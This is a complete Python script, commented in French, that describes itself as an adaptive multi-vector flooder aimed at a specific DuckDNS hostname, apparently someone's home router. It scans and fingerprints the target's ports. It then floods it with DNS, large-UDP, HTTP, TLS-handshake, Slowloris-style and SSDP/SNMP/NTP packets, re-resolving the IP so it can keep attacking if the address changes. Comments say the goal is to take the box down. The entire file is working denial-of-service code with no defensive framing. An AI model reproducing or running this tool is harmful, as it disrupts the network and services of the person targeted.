#!/usr/bin/env python3
"""
main.py - flooder adaptatif multi-vecteurs.
Remplis TARGET (nom de domaine), lance, c'est tout.
L'IP est résolue par DNS à chaque lancement.
"""

import argparse
import asyncio
import os
import random
import re
import socket
import ssl
import struct
import sys
import time

# ================= À REMPLIR =================
# Nom de domaine ciblé : résolu en IPv4 au démarrage du script.
# Aucune IP n'est figée, donc si la box change d'IP le script suit tout seul.
TARGET = "alberto4512.duckdns.org"

# True = saute le scan et attaque FORCE_PORTS directement.
# Recommandé : le scan donne des faux négatifs sur box firewalée.
SKIP_SCAN = True

# Ports tapés même s'ils sont fermés (un port fermé coûte quand même du CPU à la box)
FORCE_PORTS = [80, 53, 443, 8080, 9000, 3306, 8443]
# =============================================

DURATION = 300
SCAN_TIMEOUT = 2.5
BUDGET_TOTAL = 2800
UDP_SIZE = 1400
RUN = True

# Résolution DNS : nombre d'essais et délai entre essais avant d'abandonner.
DNS_RETRY = 6
DNS_RETRY_DELAY = 2.0

stats = {}
active = {}
budget = {}
attempts = {}

LBL = "abcdefghijklmnopqrstuvwxyz0123456789"

CURATED = [
    80, 443, 8080, 8443, 8000, 8888, 8081, 8181, 8008, 4443, 9443,
    53, 1900, 5353, 123, 161, 162, 67, 69, 137, 138, 5683, 5000, 49152,
    7547, 7548, 22, 23, 2323, 2601, 2602, 512, 513, 514, 873, 21, 20,
    1080, 1081, 3128, 8009, 9000, 9001, 9090, 10000, 5009, 3306, 5432,
    1883, 8883, 9100, 631, 515, 548, 111, 139, 445, 3260, 10001, 48080,
    18080, 28080, 38080, 58080, 60000, 65535,
]

KIND = {
    80: ("http", 9), 8080: ("http", 9), 8000: ("http", 8), 8888: ("http", 8),
    8081: ("http", 8), 8181: ("http", 8), 8008: ("http", 7), 5009: ("http", 6),
    443: ("tls", 9), 8443: ("tls", 9), 4443: ("tls", 8), 9443: ("tls", 8),
    7547: ("tr069", 6), 7548: ("tr069", 5),
    23: ("telnet", 7), 2323: ("telnet", 7), 2601: ("telnet", 6),
    22: ("ssh", 4), 53: ("dns", 10), 1900: ("ssdp", 7), 5353: ("mdns", 5),
    123: ("ntp", 6), 161: ("snmp", 8), 67: ("dhcp", 5), 69: ("tftp", 5),
    137: ("netbios", 4), 5683: ("coap", 5), 5000: ("upnp", 6),
    21: ("ftp", 3), 445: ("smb", 3), 139: ("netbios", 3), 111: ("rpc", 3),
}

SIGS = [
    (b"RouterOS", "MikroTik RouterOS", 6), (b"mikrotik", "MikroTik", 6),
    (b"TP-LINK", "TP-Link", 5), (b"TP-Link", "TP-Link", 5),
    (b"dnsmasq", "dnsmasq", 6), (b"mini_httpd", "mini_httpd", 4),
    (b"GoAhead", "GoAhead (embedded)", 5), (b"Boa", "Boa (embedded)", 4),
    (b"RomPager", "RomPager (vieux D-Link/TP-Link)", 5),
    (b"lighttpd", "lighttpd", 3), (b"Allegro", "Allegro RomPager", 4),
    (b"Huawei", "Huawei", 5), (b"ZTE", "ZTE", 5), (b"NETGEAR", "Netgear", 5),
    (b"D-Link", "D-Link", 5), (b"ASUS", "ASUS", 5), (b"cisco", "Cisco", 5),
    (b"Ubiquiti", "Ubiquiti", 5), (b"luci", "OpenWrt/LuCI", 4),
    (b"OpenWrt", "OpenWrt", 4), (b"Synology", "Synology", 3),
    (b"openresty", "openresty", 2), (b"nginx", "nginx", 2),
    (b"Apache", "Apache", 2),
    (b"SSH-2.0-OpenSSH", "OpenSSH", 2), (b"SSH-2.0-dropbear", "Dropbear", 3),
    (b"BusyBox", "BusyBox", 3), (b"micro_httpd", "micro_httpd", 3),
    (b"httpd", "httpd générique", 2),
]

PATHS = ["/", "/login", "/index.html", "/setup", "/admin", "/cgi-bin/luci",
         "/userRpm/", "/cgi-bin/webproc", "/cgi-bin/luci/", "/home.htm"]

HTTP_REQ = (
    "GET {p} HTTP/1.1\r\nHost: {h}\r\n"
    "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0 Safari/537.36\r\n"
    "Accept: text/html,*/*\r\nConnection: keep-alive\r\n\r\n"
).encode()

SSDP = ("M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\n"
        'MAN: "ssdp:discover"\r\nMX: 1\r\nST: ssdp:all\r\n\r\n').encode()

SNMP = (b"\x30\x26\x02\x01\x01\x04\x06public"
        b"\xa0\x19\x02\x04\x01\x02\x03\x04"
        b"\x02\x01\x00\x02\x01\x00\x30\x0b"
        b"\x30\x09\x06\x05\x2b\x06\x01\x02\x01\x05\x00")

TLS = ssl.create_default_context()
TLS.check_hostname = False
TLS.verify_mode = ssl.CERT_NONE


def rnd(n=8):
    return "".join(random.choice(LBL) for _ in range(n))


def dns_q(qtype=1):
    name = "%s.%s.com" % (rnd(10), rnd(6))
    p = struct.pack("!HHHHHH", random.getrandbits(16), 0x0100, 1, 0, 0, 0)
    for l in name.split("."):
        p += bytes([len(l)]) + l.encode()
    return p + b"\x00" + struct.pack("!HH", qtype, 1)


def bump(v):
    stats[v] = stats.get(v, 0) + 1


# ============ RÉSOLUTION DNS ============

def resolve(host, retries=DNS_RETRY):
    """Résout host en IPv4 (A). Plusieurs essais, choix aléatoire si plusieurs A."""
    last = "échec inconnu"
    for i in range(retries):
        try:
            infos = socket.getaddrinfo(host, None, socket.AF_INET, socket.SOCK_STREAM)
            ips = sorted({x[4][0] for x in infos})
            if ips:
                return random.choice(ips)
            last = "aucun enregistrement A"
        except (socket.gaierror, OSError) as e:
            last = e
        if i + 1 < retries:
            print("[!] résolution de %s échouée (%s), nouvel essai dans %.0fs"
                  % (host, last, DNS_RETRY_DELAY), flush=True)
            time.sleep(DNS_RETRY_DELAY)
    raise OSError("impossible de résoudre %s : %s" % (host, last))


async def refresh_ip(host, every):
    """Re-résout périodiquement et bascule sur la nouvelle IP si elle change."""
    global IP
    while RUN:
        await asyncio.sleep(every)
        try:
            new = resolve(host, retries=3)
        except OSError:
            continue
        if new != IP:
            print("\n[*] IP changée : %s -> %s" % (IP, new), flush=True)
            IP = new


# ============ RECON ============

async def tcp_probe(port, found):
    for _ in range(2):
        try:
            r, w = await asyncio.wait_for(
                asyncio.open_connection(IP, port), SCAN_TIMEOUT)
            found.add(port)
            print("  + TCP %d ouvert" % port)
            w.close()
            return
        except Exception:
            pass


async def udp_probe(port, payload, found):
    loop = asyncio.get_running_loop()
    fut = loop.create_future()

    class P(asyncio.DatagramProtocol):
        def datagram_received(self, d, a):
            if not fut.done():
                fut.set_result(True)

    tr = None
    try:
        tr, _ = await loop.create_datagram_endpoint(P, remote_addr=(IP, port))
        tr.sendto(payload)
        await asyncio.wait_for(fut, SCAN_TIMEOUT)
        found.add(port)
        print("  + UDP %d répond" % port)
    except Exception:
        pass
    finally:
        if tr:
            try:
                tr.close()
            except Exception:
                pass


async def fingerprint(port, info):
    kind = KIND.get(port, ("tcp", 3))[0]
    banner = b""
    cert = ""
    server = ""
    title = ""
    try:
        if kind == "tls":
            r, w = await asyncio.wait_for(
                asyncio.open_connection(IP, port, ssl=TLS, server_hostname=IP), 3)
            try:
                der = w.get_extra_info("peercert")
                if der:
                    cert = str(der.get("subject", ""))[:160]
            except Exception:
                pass
            w.write(HTTP_REQ.replace(b"{p}", b"/").replace(b"{h}", IP.encode()))
            await asyncio.wait_for(w.drain(), 2)
            banner = await asyncio.wait_for(r.read(1024), 2)
            w.close()
        elif kind in ("http", "upnp", "tr069"):
            r, w = await asyncio.wait_for(asyncio.open_connection(IP, port), 3)
            for p in PATHS[:3]:
                w.write(HTTP_REQ.replace(b"{p}", p.encode()).replace(b"{h}", IP.encode()))
                await asyncio.wait_for(w.drain(), 1.5)
                chunk = await asyncio.wait_for(r.read(1024), 1.5)
                banner += chunk
                if chunk:
                    break
            w.close()
        else:
            r, w = await asyncio.wait_for(asyncio.open_connection(IP, port), 3)
            try:
                banner = await asyncio.wait_for(r.read(512), 1.5)
            except Exception:
                pass
            w.close()
    except Exception:
        pass

    blob = banner or b""
    score = KIND.get(port, ("tcp", 3))[1]
    label = ""
    for sig, name, bonus in SIGS:
        if sig.lower() in blob.lower():
            label = name
            score += bonus
            break
    m = re.search(rb"(?im)^server:\s*(.+)$", blob)
    if m:
        server = m.group(1).strip().decode(errors="ignore")[:60]
    m = re.search(rb"(?is)<title>(.{0,80})</title>", blob)
    if m:
        title = m.group(1).strip().decode(errors="ignore")

    info[port] = dict(kind=kind, score=score, label=label,
                      server=server, title=title, cert=cert)


async def recon(full):
    ports = list(range(1, 10001)) if full else CURATED
    print("[*] scan de %d ports TCP..." % len(ports))
    tcp, udp = set(), set()
    sem = asyncio.Semaphore(200)

    async def guard(p):
        async with sem:
            await tcp_probe(p, tcp)

    await asyncio.gather(*[guard(p) for p in ports],
                         *[udp_probe(53, dns_q(), udp),
                           udp_probe(1900, SSDP, udp),
                           udp_probe(5353, dns_q(), udp),
                           udp_probe(161, SNMP, udp),
                           udp_probe(123, b"\x23" + b"\x00" * 47, udp)])

    info = {}
    if tcp:
        print("[*] fingerprint de %d services..." % len(tcp))
        await asyncio.gather(*[fingerprint(p, info) for p in tcp])
    return info, udp


# ============ VECTEURS ============

def make_worker(name, coro):
    async def loop():
        while RUN:
            if active.get(name, 0) >= budget.get(name, 0):
                await asyncio.sleep(0.03)
                continue
            active[name] = active.get(name, 0) + 1
            attempts[name] = attempts.get(name, 0) + 1
            try:
                await coro()
            except Exception:
                pass
            finally:
                active[name] -= 1
    return loop


def v_dns():
    async def once():
        loop = asyncio.get_running_loop()
        tr, _ = await loop.create_datagram_endpoint(
            asyncio.DatagramProtocol, remote_addr=(IP, 53))
        try:
            for _ in range(32):
                tr.sendto(dns_q(random.choice((1, 28, 255, 16))))
                bump("dns")
        finally:
            tr.close()
    return make_worker("dns", once)


def v_udp_big(port, name, size=UDP_SIZE):
    async def once():
        loop = asyncio.get_running_loop()
        tr, _ = await loop.create_datagram_endpoint(
            asyncio.DatagramProtocol, remote_addr=(IP, port))
        blob = os.urandom(size)
        try:
            for _ in range(24):
                tr.sendto(blob)
                bump(name)
        finally:
            tr.close()
    return make_worker(name, once)


def v_udp(port, payload_fn, name, n=16):
    async def once():
        loop = asyncio.get_running_loop()
        tr, _ = await loop.create_datagram_endpoint(
            asyncio.DatagramProtocol, remote_addr=(IP, port))
        try:
            for _ in range(n):
                tr.sendto(payload_fn())
                bump(name)
        finally:
            tr.close()
    return make_worker(name, once)


def v_tcp(port, name):
    async def once():
        r, w = await asyncio.wait_for(asyncio.open_connection(IP, port), 3)
        w.write(HTTP_REQ.replace(b"{p}", b"/").replace(b"{h}", IP.encode()))
        bump(name)
        await asyncio.wait_for(w.drain(), 3)
        w.close()
    return make_worker(name, once)


def v_tls(port, name):
    async def once():
        r, w = await asyncio.wait_for(
            asyncio.open_connection(IP, port, ssl=TLS, server_hostname=IP), 4)
        bump(name)
        w.close()
    return make_worker(name, once)


def v_http(port, name):
    async def once():
        r, w = await asyncio.wait_for(asyncio.open_connection(IP, port), 3)
        for _ in range(20):
            w.write(HTTP_REQ.replace(b"{p}", random.choice(PATHS).encode())
                    .replace(b"{h}", IP.encode()))
            await asyncio.wait_for(w.drain(), 3)
            await asyncio.wait_for(r.read(2048), 3)
            bump(name)
        w.close()
    return make_worker(name, once)


def v_slow(port, name):
    async def once():
        r, w = await asyncio.wait_for(asyncio.open_connection(IP, port), 3)
        w.write(b"GET / HTTP/1.1\r\nHost: %s\r\n" % IP.encode())
        await asyncio.wait_for(w.drain(), 2)
        for _ in range(6):
            if not RUN:
                break
            w.write(b"X-a: %d\r\n" % random.randint(1, 999999))
            await asyncio.wait_for(w.drain(), 2)
            await asyncio.sleep(4)
            bump(name)
        w.close()
    return make_worker(name, once)


# ============ PLAN ============

def build_plan(info, udp):
    plan = {}
    for p, d in info.items():
        k = d["kind"]
        if k in ("http", "upnp", "tr069"):
            plan["http%d" % p] = (d["score"], v_http(p, "http%d" % p))
            plan["churn%d" % p] = (d["score"] - 2, v_tcp(p, "churn%d" % p))
            plan["slow%d" % p] = (d["score"] - 3, v_slow(p, "slow%d" % p))
        elif k == "tls":
            plan["tls%d" % p] = (d["score"], v_tls(p, "tls%d" % p))
            plan["churn%d" % p] = (d["score"] - 2, v_tcp(p, "churn%d" % p))
        elif k == "telnet":
            plan["teln%d" % p] = (d["score"], v_tcp(p, "teln%d" % p))
        elif k == "ssh":
            plan["ssh%d" % p] = (d["score"], v_tcp(p, "ssh%d" % p))
        elif k != "dns":
            plan["tcp%d" % p] = (d["score"], v_tcp(p, "tcp%d" % p))

    if 53 in udp:
        plan["dns"] = (16, v_dns())
    if 1900 in udp:
        plan["ssdp"] = (10, v_udp(1900, lambda: SSDP, "ssdp"))
    if 5353 in udp:
        plan["mdns"] = (7, v_udp(5353, lambda: dns_q(), "mdns"))
    if 123 in udp:
        plan["ntp"] = (9, v_udp(123, lambda: b"\x23" + os.urandom(47), "ntp"))
    if 161 in udp:
        plan["snmp"] = (11, v_udp(161, lambda: SNMP, "snmp", 8))
    if 67 in udp:
        plan["dhcp"] = (8, v_udp(67, lambda: b"\x01\x01\x06\x00" + os.urandom(32)
                                            + b"\x00" * 192 + b"\xff", "dhcp", 8))
    if 69 in udp:
        plan["tftp"] = (7, v_udp(69, lambda: b"\x00\x01" + rnd(12).encode()
                                        + b"\x00octet\x00", "tftp", 8))
    if 5683 in udp:
        plan["coap"] = (7, v_udp(5683, lambda: b"\x40\x01" + os.urandom(2)
                                          + b"\xbb.well-known\x04core", "coap", 8))

    # Gros UDP sur tous les ports forcés : c'est ce qui fait tomber la box
    for p in FORCE_PORTS:
        if p not in (53, 1900, 5353, 123, 161, 67, 69, 5683):
            plan["udp%d" % p] = (12, v_udp_big(p, "udp%d" % p))
    return plan


def allocate(plan):
    total_w = sum(w for w, _ in plan.values()) or 1
    for name, (w, _) in plan.items():
        budget[name] = max(15, int(BUDGET_TOTAL * w / total_w))
        active[name] = 0
        stats[name] = 0
        attempts[name] = 0


async def adapt():
    while RUN:
        await asyncio.sleep(5)
        total_w = 0
        for name in list(budget):
            a = attempts.get(name, 0)
            s = stats.get(name, 0)
            if a and s / a < 0.02:
                budget[name] = max(10, int(budget[name] * 0.6))
            elif a and s / a > 0.3:
                budget[name] = min(500, budget[name] + 25)
            total_w += budget[name]
        if total_w > BUDGET_TOTAL * 1.6:
            for name in budget:
                budget[name] = max(10, int(budget[name] * 0.8))


# ============ RUN ============

async def monitor(start, plan):
    while True:
        await asyncio.sleep(1)
        el = time.time() - start
        tot = sum(stats.values())
        cols = " ".join("%s:%d" % (k, stats[k]) for k in list(plan)[:7])
        print("%5.1fs %-7s %s" % (el, "%.0f/s" % (tot / el), cols), flush=True)
        if el >= DURATION:
            return


async def main():
    global RUN

    private = IP.split(".")[0] in ("10", "192") or (
        IP.startswith("172.") and 16 <= int(IP.split(".")[1]) <= 31)

    print("[*] cible %s -> %s (%s)" % (HOST, IP, "LAN" if private else "WAN"))
    if private:
        print("[!] IP privée : la box n'est joignable que depuis son réseau.")

    if SKIP_SCAN or ARGS.skip:
        print("[*] scan sauté, attaque directe sur %s" % FORCE_PORTS)
        info = {}
        for p in FORCE_PORTS:
            k = KIND.get(p, ("tcp", 3))
            if k[0] != "dns":
                info[p] = dict(kind=k[0], score=k[1], label="",
                               server="", title="", cert="")
        udp = {53, 1900}
    else:
        info, udp = await recon(ARGS.full)
        print("\n=== RÉSULTAT DU SCAN ===")
        if not info and not udp:
            print("  aucun port ouvert. Firewall WAN / CGNAT / box injoignable.")
            print("  -> attaque forcée sur FORCE_PORTS, ça mord quand même.")
            info = {}
            for p in FORCE_PORTS:
                k = KIND.get(p, ("tcp", 3))
                if k[0] != "dns":
                    info[p] = dict(kind=k[0], score=k[1], label="",
                                   server="", title="", cert="")
            udp = {53, 1900}
        else:
            for p, d in sorted(info.items()):
                print("  TCP %-5d %-28s %s" % (p, d["label"] or d["kind"],
                                               d["title"] or d["server"] or d["cert"]))
            for p in sorted(udp):
                print("  UDP %-5d %s" % (p, KIND.get(p, ("?",))[0]))

    plan = build_plan(info, udp)
    if not plan:
        print("  aucun vecteur applicable.")
        return
    allocate(plan)

    print("\n=== PLAN ===")
    for name, (w, _) in sorted(plan.items(), key=lambda x: -x[1][0]):
        print("  %-10s poids %-3d budget %d" % (name, w, budget[name]))
    print("  total %d connexions, %ds\n" % (sum(budget.values()), DURATION))

    tasks = [asyncio.create_task(c()) for _, (_, c) in plan.items()]
    tasks.append(asyncio.create_task(adapt()))
    if ARGS.refresh > 0:
        tasks.append(asyncio.create_task(refresh_ip(HOST, ARGS.refresh)))

    start = time.time()
    try:
        await monitor(start, plan)
    except KeyboardInterrupt:
        pass
    finally:
        RUN = False
        for t in tasks:
            t.cancel()
        await asyncio.gather(*tasks, return_exceptions=True)
        el = max(time.time() - start, 0.001)
        tot = sum(stats.values())
        print("\n[+] %s envois en %.1fs (%.0f/s)" % (format(tot, ","), el, tot / el))
        ranked = sorted(((n, stats[n], attempts[n]) for n in stats if stats[n]),
                        key=lambda x: -x[1])
        for n, s, a in ranked[:8]:
            print("    %-10s %-10s succes %.0f%%" % (n, format(s, ","),
                                                     100 * s / max(a, 1)))


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("host", nargs="?", default=None,
                    help="nom de domaine ou IP (sinon TARGET est utilisé)")
    ap.add_argument("--dur", type=int, default=DURATION)
    ap.add_argument("--full", action="store_true", help="scanne 1-10000")
    ap.add_argument("--skip", action="store_true", help="saute le scan")
    ap.add_argument("--refresh", type=int, default=0,
                    help="re-résout le nom toutes les N secondes (0 = jamais)")
    ARGS = ap.parse_args()
    DURATION = ARGS.dur

    HOST = ARGS.host or TARGET
    try:
        IP = resolve(HOST)
    except OSError as e:
        raise SystemExit("[x] %s" % e)
    print("[*] %s résolu en %s" % (HOST, IP))

    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        pass
